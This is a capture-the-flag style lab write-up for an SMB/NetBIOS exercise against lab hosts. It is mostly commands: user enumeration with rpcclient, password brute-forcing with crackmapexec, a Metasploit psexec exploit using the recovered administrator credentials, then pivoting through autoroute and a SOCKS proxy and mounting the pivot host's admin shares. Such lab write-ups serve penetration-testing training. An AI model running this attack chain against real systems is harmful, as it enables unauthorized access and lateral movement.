# NetBIOS Hacking

You will learn to enumerate the SMB service and exploit it using different brute-forcing and exploitation tools. Also, it covers pivoting and how to leverage net utility to mount the shared drives in the pivot network.

## Lab Environment

In this lab environment, the user will access a Kali GUI instance. A vulnerable SMB service can be accessed using the tools installed on Kali on \[http://demo.ine.local] and \[http://demo1.ine.local.]

**Objective:** Exploit both the target and find the flag!

## Tools

The best tools for this lab are:

* Metasploit Framework
* Nmap
* Hydra
* Proxychains

## Writeup

```sh
ping -c 1 demo.ine.local
ping -c 1 demo1.ine.local
```

<figure><img src="../../../../.gitbook/assets/image (462).png" alt=""><figcaption></figcaption></figure>

```sh
nmap -sSVC demo.ine.local
```

<figure><img src="../../../../.gitbook/assets/image (463).png" alt=""><figcaption></figcaption></figure>

```sh
rpcclient -U "" demo.ine.local -N -c "enumdomusers" | sed -E 's/^user:\[(.*)\] rid:\[.*\]$/\1/'
```

<figure><img src="../../../../.gitbook/assets/image (464).png" alt=""><figcaption></figcaption></figure>

```sh
crackmapexec smb demo.ine.local -u users.txt -p /usr/share/wordlists/metasploit/unix_passwords.txt --continue-on-success | grep "+"
```

<figure><img src="../../../../.gitbook/assets/image (465).png" alt=""><figcaption></figcaption></figure>

```sh
msfconsole -q
use exploit/windows/smb/psexec
set rhosts demo.ine.local
set smbuser administrator
set smbpass password1
run
```

<figure><img src="../../../../.gitbook/assets/image (466).png" alt=""><figcaption></figcaption></figure>

```sh
run autoroute -s 10.2.29.52
background
```

<figure><img src="../../../../.gitbook/assets/image (467).png" alt=""><figcaption></figcaption></figure>

```sh
cat /etc/proxychains4.conf
```

<figure><img src="../../../../.gitbook/assets/image (468).png" alt=""><figcaption></figcaption></figure>

```sh
use auxiliary/server/socks_proxy
set SRVPORT 9050
set VERSION 4a
run
jobs
```

<figure><img src="../../../../.gitbook/assets/image (469).png" alt=""><figcaption></figcaption></figure>

<pre class="language-sh"><code class="lang-sh"><strong>sessions -i 1
</strong><strong>migrate -N explorer.exe
</strong>shell
net view 10.2.29.52
</code></pre>

<figure><img src="../../../../.gitbook/assets/image (470).png" alt=""><figcaption></figcaption></figure>

```sh
net use D: \\10.2.29.52\Documents
net use K: \\10.2.29.52\K$
```

<figure><img src="../../../../.gitbook/assets/image (471).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../.gitbook/assets/image (472).png" alt=""><figcaption></figcaption></figure>
